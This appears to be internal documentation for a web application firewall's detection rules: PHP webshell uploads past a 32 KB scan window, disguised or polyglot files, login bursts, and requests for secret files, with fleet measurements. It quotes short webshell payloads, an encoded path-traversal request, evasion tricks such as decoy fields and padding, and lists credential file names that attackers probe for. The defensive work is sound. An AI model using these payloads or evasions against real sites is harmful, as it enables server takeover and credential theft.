(`PAST_PHP_TAG_FILE`, `…PHP_SHORT_FILE`, `…PHP_ECHO_FILE`, a webshell's name
`…_FILE`). The facts' `past=1` is the body's, not the marker's (independent
review): a field whose `<?php` sits in the first 32 KB, which the Lua rules
read and let through (a long post explaining PHP), counts once any marker of
the body ends past 32 KB. In a file part that early `<?php` is 402's block
already, so a file tag adds no false hit of its own. A field (`…_FIELD`), a
call next to a superglobal (`PAST_<CALL>_SG_…`, the test corpus's tutorial)
and `HIDDEN` stay logonly in every mode (`det.body_facts_past_enforced`)
until cfm-edge reports `past` per part. The enforced tag wins over any
logged-only part, so a decoy field in front of the shell file cannot turn the
block into a log line. Known limit: decoy parts that fill the 4 KB line hide
the shell (`HIDDEN`, logonly).

**Past per marker (2026-12-19, cfm-edge #83).** A line with `pm=1` marks, per
part, each marker that ended past the window (`+past_<marker>`; `p.past` in
the parsed facts). There 418 counts a **field** only on what the Lua rules did
not read: a PHP-context marker that is itself past, or a call and a superglobal
of which at least one is past. A `<?php` in a long post's first 32 KB with a
later `system(` is no longer a hit (it was the reason 418 blocks files only).
A **file** counts on any PHP context once some marker of that same part is
past (no longer a marker in another part): an opener can end just inside the
window while what makes it PHP lies beyond (`<?=` ending at byte 32768, then
`` `$_GET[c]` ``), where 402 and 415, which need the expression, see nothing
(independent review). A file's early `<?php` is 402's block anyway. What
it does not change: `past_` means *some* occurrence ended past the window, so
a post with a second `<?php` block after 32 KB still counts. Fields therefore
stay logonly, now measured on this sharper signal, until a burn-in says
otherwise.

**Fields stay logonly (decided 2026-12-21, re-measured 2027-01-04).** The
first burn-in with `pm=1`, every node, 2026-12-19 17:46 to 12-21 (~2.5
days, the test address left out): 5 field hits, all one shop's Code
Snippets saves under a language prefix (`/el/wp-json/code-snippets/...`,
`/en/...`; the Code Snippets exemption matches only the root `/wp-json/`),
and **no attack**. The attacks of those days came through other rules (416's
PHPUnit `eval-stdin`, 402, 419). Blocking fields would only have stopped that
shop. They stay logonly; the next reading decides again. A field block needs
attacks that only 418 sees in a field, and then the Code Snippets exemption
under a language prefix in the same change (`docs/ROADMAP.md` §1, "The
plugin installer under a WordPress prefix", for why a prefixed exemption
needs care). Without `pm=1` (an older cfm-edge) the body-wide `past=1` stands
for every marker, as before. Held, both run late, 419 first, right after
415, so an armed block family that also sees the request keeps the headline
and the ban. A body the edge does not read for the WAF has no facts there, and
419 stands down.
What it can wrongly stop: a script-named file whose bytes are not text (a
zip or tar `.phar`, a UTF-16 `.php`) is a `DISGUISE`; a per-vhost exclude of
419 is the remedy. In a binary part a call alone (`eval(` in a PDF's own
JavaScript, `system(` quoted in a document) is not a `POLYGLOT`: it needs PHP
context (`<?php`, a webshell's name, `<?=` next to a call or a superglobal) or
a call next to a superglobal (2026-12-17 review). Both read cfm-edge's body facts
(`$cfm_body_facts`, the `ngx_cfm` module, `docs/edge-body-facts.md`): the whole
body, multipart and urlencoded as PHP reads them, with the parts, their names,
extensions, declared types, the class their bytes are, `~mm` and the markers in
each. cfm.lua reads the line once the body is read (the module finishes it at
the body's last buffer) and parses it (`cfm_waf_detectors.parse_body_facts`).
No line (an edge without the module, `cfm edge body off`, a body not read) is
"not reported": both rules stand down, never read it as clean.

- **418** `WAF_PHP_WEBSHELL_BODY:FACTS_PAST_<MARKER>_FILE|_FIELD`: PHP in a
  body with a marker past the 32 KB the rules here read (`past=1`). A part
  counts when it holds PHP context, or a call next to a request superglobal
  (narrowed 2026-12-16, tag `…_SG_…`):
  - PHP context: `<?php`, `<?=`, the verified short tag `<?` (`php_short`), a
    webshell's name;
  - a call: `eval(`, `system(`, `move_uploaded_file`, `php://`, …;
  - a superglobal: `$_GET`, `$_POST`, `$_REQUEST`, `$_COOKIE`, `$_SERVER`,
    `$_FILES`, `$GLOBALS` (`sg_*`).

  A bare `eval(` in an article is neither. With no listed part to name and
  `hidden>0` on the line (cfm-edge #68: a part with evidence that did not
  fit in the 4 KB line, normally not one of the files PHP reads), the tag is
  `FACTS_HIDDEN` (2026-12-18; `docs/edge-body-facts.md`). Weak and noisy by
  design (any marker past 32 KB, any evidence hidden): a measurement, and it
  stays logonly even if 418 is promoted. `php_short` and `sg_*` come with
  cfm-edge's parser of 2026-12-16 (cfm-edge #61). On an older cfm-edge the
  only marker of a short-tag shell is its call, so 418 does not see it there
  (logonly: a gap in the measurement, not in the blocks). Ship that cfm-edge
  first. The facts say past for the body, not for one marker, so the tag
  names the first part that qualifies.

  **Code editors (2026-12-19).** A field that only an authenticated editor's
  save reads, on that editor's own path, does not count; PHP in any other
  part of the same body still does (`BF_PAST_EDITOR_FIELDS`,
  `cfm_waf_detectors.lua`):
  - WordPress's theme / plugin file editor: `newcontent` on
    `/wp-admin/admin-ajax.php` (its `edit-theme-plugin-file` save),
    `theme-editor.php` and `plugin-editor.php`;
  - WPCode: `wpcode_snippet_code` / `wpcode_snippet_text` on
    `/wp-admin/admin.php` with `page=wpcode-snippet-manager` in the query.

  Every 418 hit on the fleet from 2026-12-16 to 12-18 was one of these
  (`cfm.waf.log`: rigel 2 theme-editor saves, titan 1 WPCode save; the
  replay of every `body_facts.log`: rigel 12, titan 1, before; 0 after, 5.2 M
  lines on 8 nodes; every one of those saves, rigel's 12 and titan's 40
  WPCode lines past 32 KB, meets the conditions below). Keyed on the path,
  which is in the request line, and on the field's **name**, never on
  admin-ajax's `action` value, which can sit past the 32 KB the Lua reads
  (FP case 6). A sender may name a field `newcontent`, but a vulnerable
  handler reads its own field: WordPress core reads `newcontent` only in
  `wp_ajax_edit_theme_plugin_file` (logged in, nonce, `edit_themes` /
  `edit_plugins`), WPCode its snippet fields only in its own save. The
  boundary is which code reads that name, as for the installer and the code
  editors (FP case 7), not a login: WordPress runs every plugin's `init` /
  `plugins_loaded`, and admin-ajax its `nopriv` hooks, before any login
  check.

  The skip holds only where each of these holds; otherwise the part counts
  (independent review, 2026-12-19):
  - **complete facts**: no `hidden=`, `drop=` or `cut=1`. Otherwise editor
    fields are free decoys: 100+ `newcontent=<?php` fields push the real
    shell out of the 4 KB line, and 418 would say `HIDDEN` (logonly) instead
    of `PAST_…`;
  - **each editor field once** (WordPress and WPCode send it once);
  - **the raw path** (`$request_uri` before `?`) equals the editor's, case
    and all: no `%`, dot segment or `//`. nginx's `$uri` decodes and merges
    them (`/x/up.php/..%2f..%2fwp-admin/admin-ajax.php` is `$uri`
    `/wp-admin/admin-ajax.php`, while an origin that allows encoded slashes
    runs `up.php`);
  - **WPCode's `page=` once**, never `page[]`, in a query without `%` (PHP
    keeps the last duplicate and decodes names: `pa%67e=` is `page`).

  The module's name token turns a byte outside `[A-Za-z0-9._-[]/+]` into
  `_` (cut at 40), so `newcontent`, which has no `_`, is exactly PHP's key;
  a WPCode name's `_` may stand for another byte (`wpcode%00snippet_code`), a
  key no editor reads. A file part of that name, another case
  (`NewContent`), `newcontent[]`, another path or another `page=` counts.
  **Residual:** a vulnerable handler that writes the whole `$_POST`, or a
  field whose name the sender chooses, to a file.
  Another editor that trips 418 on one site gets the operator's rule-scoped
  exclude (`--type path --rule 418 --scope <host>`); one seen on several
  sites goes into the list.
- **419** `WAF_UPLOAD_CONTENT:FACTS_DISGUISE|FACTS_POLYGLOT`: an uploaded file
  that is not what it claims, whole (402 / 412 / 415 read within 32 KB): a
  script extension whose bytes or declared type promise another format
  (`shell.php` as `image/jpeg`; `~mm`), or an image / PDF / audio file with a
  PHP marker (the echo tag only next to a call or a superglobal).

**`<?=` alone in a binary part is no evidence** (2026-12-17). The tag is
three bytes. In megabytes of binary data it turns up by chance, even in the
form cfm-edge verifies there (followed by PHP-shaped bytes). So in an image, a
PDF, audio, an executable or bytes cfm-edge could not name (class `bin`), both
rules count it
only next to a call or a request superglobal, as a shell's has
(`<?=`$_GET[c]`?>`, `<?=system($_GET[c])?>`). Chance bytes never also spell
`$_get`. `<?php`, the verified short tag and a webshell's name count alone.
The replay below found the lone tag only in WordPress media uploads (JPEG /
PNG / WebP of 0.1–3 MB, through `async-upload.php` and
`/wp-json/wp/v2/media`) and in an app's own 1.5 MB binary deploy upload,
never in an attack.

**Simulation (2026-12-16).** `scripts/waf_corpus/body_facts_corpus.lua`
writes 15 attacks and 11 benign bodies of the shapes the facts are for, and
`run.lua --facts-bin` sends each whole body through cfm-edge's own parser
(`modules/cfm_body`, `cargo build --release --example facts`) and the
WAF, as the edge does:

```bash
luajit scripts/waf_corpus/body_facts_corpus.lua /tmp/bfc
luajit scripts/waf_corpus/run.lua --facts-bin <cfm-edge>/modules/cfm_body/target/release/examples/facts --out /tmp/bf.tsv /tmp/bfc
```

- **9 of the 15 attacks only 418 / 419 see.** The Lua rules read 32 KB and
  miss them all:
  - PHP in a form field past 32 KB (plain and %-encoded), in a JSON body, in
    a text upload with a webshell name;
  - a JPEG polyglot past 32 KB, and a second file after a large first one;
  - after 418's narrowing and cfm-edge's `php_short` / `sg_*`: a short-tag
    shell, a shell with no function name (`$f($_POST[2])`), and a
    `<? echo shell_exec(...)`.
- **The other 6 the Lua rules block already** (401 on the name, 402 / 415 on
  the content). There 418 / 419 never run: a block ends the check before
  the late group. The facts saw them all: `~mm` on `shell.php` as
  `image/jpeg` and on `shell.php.jpg`, `php_echo` on the GIF short tag,
  `heif_mp4` with `php_tag` on the MP4.
- **Benign:** 10 of 11 clean. The first run's one hit, 418 on an article
  naming `eval(` past 32 KB, is gone with the narrowing. What remains is a
  PHP tutorial that names `$_GET` and `system()` in its prose, a call next
  to a superglobal. That is the shape to watch in the burn-in. The 60 KB
  plugin-editor save stays clean when its PHP is within 32 KB (the fleet's
  editor hits had markers past it).
- **Prefilter misses:** none. Every attack's facts held a marker.

**Replay of the fleet's facts (2026-12-17).** `replay_body_facts.lua` (below)
ran both rules over every body the 8 nodes' `body_facts.log` held.

- **The whole log, 3.13 M bodies since 14–16 Dec.** The false hits were:
  - the chance `<?=` in WordPress media uploads (fixed by the rule above);
    most of these came from the parser before cfm-edge #56, which counted a
    bare `<?=` in a binary format;
  - the WordPress theme / plugin editor (`admin-ajax.php`, `newcontent`);
  - cPanel File Manager saves on `/cpsess…` (the replay now skips these:
    Step 0d passes them before the WAF).
- **The current parser only (1.64 M bodies since 2026-12-17 02:45), live hits
  matching:**
  - **419: 12 hits, all attacks.** 10 `DISGUISE` (`.php` sent as GIF / PNG /
    JPEG with `eval` / `system` / `file_put_contents`, a wp-file-manager
    connector upload). 2 `POLYGLOT` (a DedeCMS `select_images_post.php` PNG
    with `<?php` and `move_uploaded_file`).
  - **418: 3 hits, none an attack.** One WordPress editor save of a plugin
    file larger than 32 KB, and two binary deploy uploads carrying a lone
    `<?=` (gone with the rule above).

**After the echo change (#2133), 2026-12-17 evening:** 3.2 M bodies on the 8
nodes, the test address's own samples left out. **419: 12 hits, all attacks,
0 false.** 9 on one node (8 `.php` sent as GIF with `<?php`, `eval` and
`$_POST`; a wp-file-manager connector upload of a `.php` as PNG with `system`
and `$_GET`), 2 DedeCMS `select_images_post.php` PNG `POLYGLOT`s, 1
`wp-comments-post.php` with a comment-image field carrying a `.php` as GIF.
**418: 1 hit, the WordPress editor save.** Live, 419 logged none of them:
an armed rule earlier in the check blocked the same requests first (401 on
the `.php` file name; the replay passes a placeholder body, so it cannot see
401), and a block ends the check before the late group. So 419's 403 lands
where 401 / 402 / 415 do not look: PHP past 32 KB in a file part. The test
address's samples (run 2, 56 of 56) answered as the container did. So
419 went to block on 2026-12-18 (ROADMAP §9f promotion criteria). 418 was not
ready: its one false-hit shape was the WordPress editor's save, whose
`action=edit-theme-plugin-file` falls past the 32 KB the Lua reads, and an
exemption keyed on that action is the unsafe kind (FP case 6). The code
editors' fields (2026-12-19, above) take it out by the field that holds the
PHP instead.

**Replay 2026-12-19, every `body_facts.log` on the 8 nodes (5.2 M lines,
2026-12-16 to 12-19):**
- **418:** 13 hits before the code-editor fields (rigel 12 `newcontent`,
  titan 1 WPCode), **0 after**.
- **419:** 128 hits, **all attacks, 0 false**: a campaign on 12-18 / 12-19
  posting a `.php` as `image/png` with `shell_exec` / `system` and
  `$_GET` / `$_POST` to `admin-ajax.php` (earth 52, speedhost 16, virgo 16,
  mars 16), PrestaShop module upload exploits (`.php` as JPEG with
  `move_uploaded_file`), the comment-image upload (`ns_image_upload`),
  wp-file-manager, and `.php` / `.php5` / `.phtml` as JPEG with
  `base64_decode` and `file_put_contents`.

### Rule 420 — the body's own delimiter inside a file (`rule_body_facts_glued`)

`WAF_UPLOAD_CONTENT:FACTS_GLUED`, **block since 2026-12-23**, an edge 403 with
its ban held (`HoldAutoblock`, `RULE_420 = 0`). cfm-edge's body facts say
`glued=1` when the multipart delimiter of the body itself (`--` and the
boundary, the rest of the line empty) stands inside an uploaded file and not at
the start of a line. PHP may then read other parts from the body than the ones
the facts list, and 418 / 419 judge the listed ones; so the body is refused.

- **What it can wrongly stop:** nothing seen. Browsers and HTTP libraries pick
  a random boundary, which no file holds. A home-made client with a fixed one
  (of any length, such as one copied from an example) that uploads a text
  quoting its own requests, indented or as a patch, would hit it; an exclude of
  420 on that path is the remedy.
- It blocks without a burn-in (CLAUDE.md §6): the marker is the evasion
  itself, not a shape ordinary requests share. Read its hits after the first
  days all the same (`cfm.waf.log`, rule 420).
- It runs last but for 613, so any rule that names a payload in the same
  request keeps the headline, and the ban an operator may have armed for it. The code-editor and installer endpoints are not exempt.
- An older cfm-edge does not write `glued`: the rule stands down.

### Replaying the body facts

To measure a body-facts rule change on everything a node has seen, run the
WAF over its `body_facts.log` (read-only; the node's own Lua modules):

```bash
zcat -f /var/log/cfm-edge/body_facts.log* | \
  luajit scripts/waf_corpus/replay_body_facts.lua --lua /var/lib/cfm/lua \
    --since 2026-12-17T02:45 --skip-ip <your test address> > /tmp/hits.tsv
```

On a node without `luajit` use cfm-edge's own build of it:
`/usr/lib/cfm-edge/luajit/bin/luajit-2.1.*`. To try a change before it ships,
point `--lua` at a checkout's `configs/lua`. The tool prints one TSV line per
418 / 419 / 420 hit (rule, reason, method, path, time, facts) and a summary on
stderr.

It differs from the live WAF:
- it cannot see `cfm.lua`'s gates before the WAF, so a body the edge did not
  read for the WAF still counts;
- it skips `/cpsess` URIs on every host, not only the cPanel proxy
  subdomains;
- it passes the logged URI as written, where the edge passes the normalised
  one;
- as at the edge, a rule that blocks first ends the check, so a body another
  rule already blocks does not show among 418 / 419's hits.

So read a hit as "the rule would match", and compare with `cfm.waf.log`. A
line it could not read is counted (`malformed=`, `unparsed=`), never dropped
silently. `cut=` and `hidden=` in the summary count the lines whose facts are
incomplete (an older cfm-edge's cut line; parts with evidence a cfm-edge
from #68 could not list), and a line with `hidden>0` is a candidate even
without a visible marker.
Use `--since` for the time the node got the cfm-edge parser you measure:
older lines were written by an older parser.

**Pre-filter measurement.** cfm.lua logs `[cfm] body_facts_prefilter_miss
waf_rule_id=<id>` (WARN, once a minute per rule) when a body-PHP rule
(`BODY_FACTS_PREFILTER_RULES`: 402, 404, 412, 415, 416, 417, 437,
438) hits a body whose facts hold no marker at all: what skipping the Lua body
scan on clean facts would miss. Off with `body_facts_prefilter_log = false`.
The plan of record for moving the body scan into the module is
`docs/ROADMAP.md` §9f.

### Fleet read of 702, 10029 and 415 (2026-11-17, 14 days, 8 nodes)

| Rule | Hits | What they were | Decision |
|---|---:|---|---|
| 10029 Fabrik `[eval]` | 10 | all `EVAL_ZERO` (`[eval]=0`) from Greek users on three Fabrik sites (Fabrik's own form); `EVAL_ARG` only from the dmkomotinis attacker | **block**, armed (WAF_CVE): the first probe bans |
| 702 C2 tunnel | 355 | 176 `RENTRY` on `zort.me/shorten` (a URL shortener we host, the known FP source of 611); the rest comment spam with tunnel links, a Joomla `component/ajax` poller, `/wp-22.php?sfilecontent=<?php` writers | stays `challenge_v2`; `zort.me` needs a rule-scoped exclude (operator) |
| 415 upload deep | 2 | both `/wp-admin/async-upload.php` from Greek admins (media library) | stayed logonly; its tag now names the file's extension (`UPLOAD_PHP_TAG_DEEP:<ext>`). Promoted to block (ban held) on 2026-11-24, see "Rule 415" |

**702 reads `raw.githubusercontent.com/` and `gist.githubusercontent.com/` in
the query only (2026-12-21).** 14 days on the 8 nodes: 46 `GITHUB_RAW` hits,
40 from Greek members of www.mathematica.gr (orion) posting code links in
`posting.php` / `ucp.php` bodies (challenged), 6 SSRF probes (`/_image?url=`,
`/o/get/image?url=`, an openapi-generator POST), 5 with the URL in the
query (read to the same cap as the args + body surface, so query padding does
not push the URL out of reach). The one body probe is lost; a body that fetches and runs one (`curl
…|sh`, `file_get_contents`) is left to the RCE and PHP-code rules. Paste, webhook and tunnel
hosts still count anywhere.

## Rule 501 — `rule_auth_burst` (login submissions)

Family `WAF_AUTH_BURST`, `challenge_v2`. Counts credential **submissions** per
IP across vhosts: `auth_burst_threshold` (8) in `auth_window_sec` (20 s), then
the rule's mode.

**Counts** a POST to a login endpoint whose body carries a password field,
read as PHP reads it (`php_request_fields`): WordPress `wp-login.php` `pwd`;
Drupal `/user/login` `pass`; Joomla `/administrator/index.php` `passwd`;
OpenCart `/admin/index.php` and custom `…/login` forms `password` / `pass` /
`pwd` / `passwd`; Magento `login[username]` + `login[password]` (on those, or
on its admin route alone); phpMyAdmin `pma_password` on a `phpmyadmin` path.
`route` / `_format` are read as PHP registers them (`%5Fformat`, `.format`;
the route after leading blanks, as OpenCart 4 trims it). A JSON body counts
by the same keys, `\u00XX` decoded; Drupal's REST login
(`/user/login?_format=…`) counts whatever the body. Login-page GETs and admin
navigation never count; XML-RPC is 510-512's.

**Padded bodies.** A POST to a **login-only** endpoint (`wp-login.php`,
`/user/login`, `…/login`, `/admin/login`, Magento's admin login paths,
OpenCart `route=common/login`) whose body the edge cut at
`waf_body_max_len` (32 KB) or did not read counts by its path: no login form
is that big, and padding would push the password past the cut. The Joomla /
OpenCart admin index serves every admin action, so a big body there does not
count.

**Direct clients** are capped at `auth_burst_direct_mode` (default
`challenge_v2`; never stronger than `rule_auth_burst`; an unknown value reads
as `logonly`); a proxied client gets the rule's mode. Burn-in (86 h, six
nodes): ~1 850 direct hits, all but 9 single hits from hosting / VPN / Tor
ASNs, no Greek ISP, no relay (QUIC.cloud, Sucuri, an office NAT), no admin
retrying a login. Step back with `auth_burst_direct_mode = "logonly"`. An
untrusted relay reads as one direct client across every vhost: look for one
in `waf_rule_detail 501` before blaming the rule.

**Cleared clients.** `post_clearance_action` makes a challenge-tier hit
`logonly` for a cleared client, so one solve would allow unlimited logins.
cfm.lua refuses a cleared client's submissions past the threshold (403,
`X-CFM-Action: login_capped_pc`, a `login_capped_pc` edge error-log line) until
the window closes, and pushes the hit as `logonly`, so it never earns a ban.
501 counts wherever it sits in the hit list (keying on the headline let one
junk `<script` arg, 302, switch the cap off). A resumed POST passes once per
IP per window. Evidence: in three weeks 501 fired ~15 800 times, all
`challenge_v2` but 7 converted hits from real users (Greek ISPs, a `cpanel.`
login, an office tool); a ban would have hit them, a 20 s refusal does not. A
cleared client at the cap still gets ~21 tries a minute; banning that needs a
failed-login count that sees the origin's answer (planned, `docs/ROADMAP.md`).

**Panel ports** read no body (`body_unread`), so 501 never runs there;
cPanel's `login_log` detector (`internal/detectors/cpanel`) bans repeated
failures.

**Not counted** (the path test reads `ngx.var.uri`): Drupal 7
`/index.php?q=user/login`; Joomla `POST /administrator/` and its frontend
login (`option=com_users&task=user.login`); WooCommerce `/my-account/`;
Adminer; a password in a POST's query string; a Joomla admin login, an
OpenCart 3 login on any route but `common/login`, or a Magento admin login on
its bare route, padded past the cut; field names outside the list
(`session[password]`, Symfony `_password`, an array-wrapped or BOM-prefixed
JSON body). An OpenCart admin customer save sends an empty `password=` and
counts; eight in 20 s is not a workflow.

## Rule 104 — `rule_secret_file_path` (a secret file asked for by name)

Family **`WAF_SECRET_FILE`**, reason `WAF_SECRET_FILE:<tag>`, `logonly` from
2026-12-13, **`block` (an edge 403) since 2026-12-20, its ban held**
(`HoldAutoblock`, `RULE_104 = 0`; see Tiers). Fires on a GET, HEAD or POST
(Apache's default handler serves a static file to a POST too) whose path names
a file that holds secrets:

| Tag | Match (lowercased decoded path) |
|---|---|
| `GIT`, `SSH_DIR`, `AWS`, `PROC_ENVIRON` | the path contains `/.git/`, `/.ssh/`, `/.aws/`, `/proc/self/environ`; or the last segment is exactly `.git` / `.git-credentials` (`GIT`) |
| `ENV` | last segment `.env`, or `.env.<x>` unless a dot-separated word of `<x>` is `example`, `sample`, `dist` or `template` |
| `HTPASSWD`, `SSH_KEY`, `HISTORY` | last segment exactly `.htpasswd`; `id_rsa`, `id_dsa`, `id_ecdsa`, `id_ed25519`; `.bash_history`, `.zsh_history`, `.sh_history`, `.mysql_history`, `.psql_history`, `.python_history` |
| `TERRAFORM`, `CREDENTIALS` | last segment ends `.tfstate`, `.tfstate.backup`, `.tfvars`, `.tfvars.json`; `credentials.json`, `service-account.json`, `service_account.json` |
| `WPCONFIG` | last segment starts `wp-config.` (`wp-config.php` and every copy: `.bak`, `.old`, `.txt`, `.php~`, `.php.swp`); `wp-config-sample.php` does not |
| `PHP_BACKUP` | last segment contains `.php.bak`, `.php.old` or `.php.save`, or ends `.php~`, `.php.swp`, `.php.swo`, `.php.orig` (an editor leftover is served as source) |
| `CRED_DOTFILE` | last segment exactly `.npmrc`, `.pypirc`, `.netrc`, `.pgpass`, `.my.cnf`, `.s3cfg`, `.boto` |
| `DOCKER`, `KUBE` | the path contains `/.docker/` or `/.kube/`; or the last segment is exactly `.dockercfg` (`DOCKER`) |
| `SFTP_CONFIG` | last segment exactly `sftp-config.json` or `.ftpconfig`; or the path ends `/.vscode/sftp.json` |
| `APPSETTINGS` | last segment `appsettings.json` or `appsettings.<env>.json` |
| `APP_SECRETS` | last segment exactly `secrets.yml` / `.yaml`, `database.yml` / `.yaml`, `parameters.yml` / `.yaml` |
| `DOCKER_COMPOSE` | last segment `docker-compose.yml` / `.yaml` or `docker-compose.<env>.yml` / `.yaml` |
| `WP_DEBUG_LOG` | the path ends `/wp-content/debug.log` |
| `SQL_DUMP` | last segment `<stem>.sql`, `.sql.gz`, `.sql.zip`, `.sql.tar.gz` or `.sql.bz2`, the stem one of `database`, `dump`, `db`, `backup`, `mysql`, `db_backup`, `data`, `mysqldump`, `dbdump`, `www` (no generic `*.sql`: a site may publish one) |
| `BUILD_CONFIG` | last segment `<stem>.js`, `.cjs`, `.mjs`, `.ts`, `.cts` or `.mts`, or the bare stem (Apache's MultiViews serves `knexfile.js` for `/knexfile`), the stem one of `ecosystem.config`, `next.config`, `nuxt.config`, `vite.config`, `webpack.config`, `webpack.mix`, `gatsby-config`, `knexfile`, `ormconfig` (a JavaScript project's build or process config: pm2's environment, a bundler's env block, the database credentials) |

The rows from `CRED_DOTFILE` down were added on 2026-12-20, each a name the
fleet's edge logs showed scanners asking for that day (a GCP sweep of
~1 300 addresses on orion alone), all of them already on the malpath list
(the four dump names it lacked were added there too).

`BUILD_CONFIG` was added on 2026-12-21, after the same sweep asked every node
for these names. No page loads a build config, and four days of the 7 edge
nodes' access logs held no 200 from a real one (every 200 was an app's
catch-all page), although such files do sit in docroots (a WordPress plugin's
`webpack.config.js`, a Laravel app's `vite.config.js`, a Next.js project's
`next.config.js`). A `.js` one used to reach the origin uninspected: the
static-asset locations of `cfm-edge.conf` (css, js, fonts, images, maps) skip
cfm.lua. Their regex now leaves these names to cfm.lua with a negative
lookahead that holds the names of that leg of the rule, and
`TestNativeWAFRules_104BuildConfig` fails when the two lists differ. A read
(GET / HEAD / OPTIONS) of every other `.js` stays on the static path, out of
every rule's reach. Any other method does not (2026-12-22): a site that
rewrites unknown files to index.php runs PHP for `POST /x.js`, so the static
locations hand it to `@cfm_static_write`, which is `location /` with cfm.lua
(`cfm_static_write_test.lua`). What is left there is a GET whose query attacks
such a site.

Every exact name in the table (`.env`, `.git`, `.git-credentials`, `.htpasswd`,
the SSH keys, the histories) also matches its editor copy `name~`.

**Why.** The malpath list (`webdetector_malpaths.txt`, CHALLENGE_PATHS and
MALPATH) names the same files, but the daemon reads it from the access log:
the request that starts the malpath challenge has already been answered by
the origin. While the file does not exist that costs nothing; when it does,
the first request gets it (a site served its `.php.bak_pre_android` copies
with 200, 2026-12-13). Rule 201 scores `/.env`, `/.git/` and `wp-config.php`
too, but only once the User-Agent scored (empty, a script library): scanners
send a browser's, and on earth it had 0 `URI_ENV` / `URI_WPCONFIG` hits on a
day with thousands of such requests in the access log.

**Never matches.**
- A WebDAV verb (PUT, DELETE, MOVE, COPY, PROPFIND, ...).
- A WebDAV target (`is_webdav_target`, shared with rule 403): a path with
  `/remote.php/` (Nextcloud / ownCloud), or a `webdisk.<domain>` Host under
  cfm.lua Step 0d's gates (a registrable domain, `proxysubdomains=1` +
  `proxysubdomainsoverride=0`). A sync client reads every file it syncs, a
  `.git/` or a `.env` included, with a plain GET. Outside those gates a
  `Host: webdisk.x` is the client's own word and the rule runs.
- A cPanel session path (`/cpsess<N>/…`): File Manager's viewer reads a
  customer's `.env` or `wp-config.php` there, on the panel ports and the
  proxy subdomains. A docroot holds no `/cpsess<N>/` directory, so the skip
  leaks nothing.
- `.env` templates; a name that only contains a secret name
  (`/blog/environment/`, `.envrc`, `id_rsa.pub`, `wp-config-sample.php`).
- A single-page app's runtime config: `/config.json`, `/config.js`,
  `/env.js`, `/env.json`, `/runtime-config.json`, `/firebase-config.json`,
  and the `.js` ones the browser loads too (`/runtime-config.js`,
  `/aws-exports.js`).
  The 2026-12-20 sweep asked for them more than for anything else, but sites
  on the fleet serve them to their visitors' browsers (greenstrom.gr,
  ivessel.ai, with 200), and a Firebase web config is public by design.
- A session path also covers cPanel's own database backup download
  (`/cpsess<N>/getsqlbackup/<db>.sql.gz`).

**To measure in the burn-in.** Shapes that match without being a secret,
to count before a promotion (narrow the match or write an exclude if they
show up):
- `*credentials.json` matches an API route such as
  `/api/user-credentials.json`.
- `/.ssh/` matches a code forge's dotfiles view
  (`/u/dotfiles/src/branch/main/.ssh/config`).
- `wp-config.` matches a non-copy outside WordPress (`/wp-config.json`, a
  slug such as `/blog/wp-config.php-explained`; WordPress slugs carry no dot).
- A POST matches git's smart HTTP served from a working tree
  (`POST /project/.git/git-upload-pack`), itself an exposure of the tree.

**Tiers.** Logonly for the burn-in, 2026-12-13 → 12-20. The read before the
promotion (cfm.waf.log, 6 nodes, 7 days): ~136 000 hits from ~54 000
addresses counted per node (orion 21 142, earth 50 265, virgo 23 761, mars 15 511, titan
14 713, rigel 10 718), every sampled one a scanner's; none of the four shapes
above from a visitor; no POST to a `.git` path; the GR/CY hits were scanners
(a residential range walking `.php.save` / `.git/` names on mars) or one
person reading their own `wp-config.php.bak-…` with curl (a 403 is right
there too). That day a GCP sweep reached PHP with thousands of these names
on every node, the first request per address served by the origin.

`block` since 2026-12-20: an edge 403 for that request only, with the ban
held per rule (`"hold": true`, `RULE_104 = 0`): the
sweeps rotate addresses faster than a per-address ban helps, and the malpath
challenge and its escalation stay what bans. `RULE_104 = 1` arms the 6h nft
ban. It runs late, after the held rules, so the promotion moved nothing else.
The promotion arms the rule on the panel ports too (CLAUDE.md §6); both edges
pass the decoded `ngx.var.uri`, query excluded, and a `/cpsess<N>/` path
(File Manager, the database backup download) never matches.

## Rule 202 — `rule_ua_quoted` (a User-Agent wrapped in quotes)

Family **`WAF_UA_QUOTED`** (`WAF_BAD_UA` until 2026-12-29), `block`, ban held. Fires when the
User-Agent's first byte is a double quote: `"Mozilla/5.0 (Macintosh; Intel Mac
OS X 10_15_7) … Chrome/142.0.0.0 Safari/537.36"` (nginx logs the quote as
`\x22`). No browser sends one; a quoted value pasted into a headless tool's
config does.

**Why.** A form-spam tool on every edge node (2026-11-26, one to one and a half
days of logs): ~7 300 requests from ~210 addresses, ~93 % of them Tor exits
(earth), the rest VPN / datacenter ranges. It fills Contact Form 7, comment,
WooCommerce / OpenCart / WHMCS registration and ticket forms, so the site
mails its text to third parties (myip.gr's WHMCS, ticket 623054); about a
quarter of the fleet's CF7 POSTs that day were its. Per-IP counting never sees
it: a few requests per address, one site visit each.

**Tiers.** `block` since 2026-12-29, after a month of logonly: ~3,500 distinct
requests on every node, no visitor. The ban is held (`RULE_202 = 0`): the
addresses are Tor exits. Its family is its own because a block rule in
`WAF_BAD_UA` would arm the ban of 201's blocks, and it is recorded behind every
armed block. The tool can drop the quotes in one edit, so this is a cheap tell,
not a defence.

## Rule 614 — `rule_unanswered` (a request that a rule could not be asked about)

`WAF_UNREAD:<why>`, `challenge_v2` since 2026-12-28 (operator). At `block` hold its ban (`hold`). cfm-edge's engine
(18, `phase: unanswered` in cfm-edge's `NATIVE-WAF.md`, "Engine 18") says when a rule that
acts could not be asked about a request, and why:

- `BUDGET`: the request costs more work than the engine spends on one;
- `BODY`: its body can be read in more than one way, or not as far as the rule asks. A second
  body inside an uploaded file is 420's block already;
- `FAULT`: a rule on the request failed on it. A fault of ours: `edge_error_tail` with
  `panicked` names the rule, and after three the worker no longer runs it. (A rule on a body
  that fails ends the worker, and the request with it.)

The rule's Lua twin, where it has one, still looks at such a request. Without it nothing else
does, and a sender could choose to be one: hence a challenge, which a person passes. After
clearance it is `logonly`.

- **`modes` in `configs/cfm-waf.rules`** sets each reason apart
  (`"modes": {"BUDGET": "block", "FAULT": "logonly"}`). Of several reasons the engine says the one
  with the strongest mode.
- **A hit only where one of the rules not asked would act on this request:** it is at a
  challenge or a block on this node (a tag's mode counts), decided by the engine, not excluded for the vhost,
  and not one that stands down on a plugin's installer. A vhost that excludes 420 has no
  `BODY` either: that shape is what 420 is about.
- **Not for what is not the sender's doing:** the engine or the body facts off, an older
  cfm-edge, a rule that the worker gave up.
- **A site owner cannot switch it off** (as `WAF_CVE` and `WAF_WEBSHELL`): with the site's WAF off it
  stands for the rules of those two that could not be asked, and for no other.
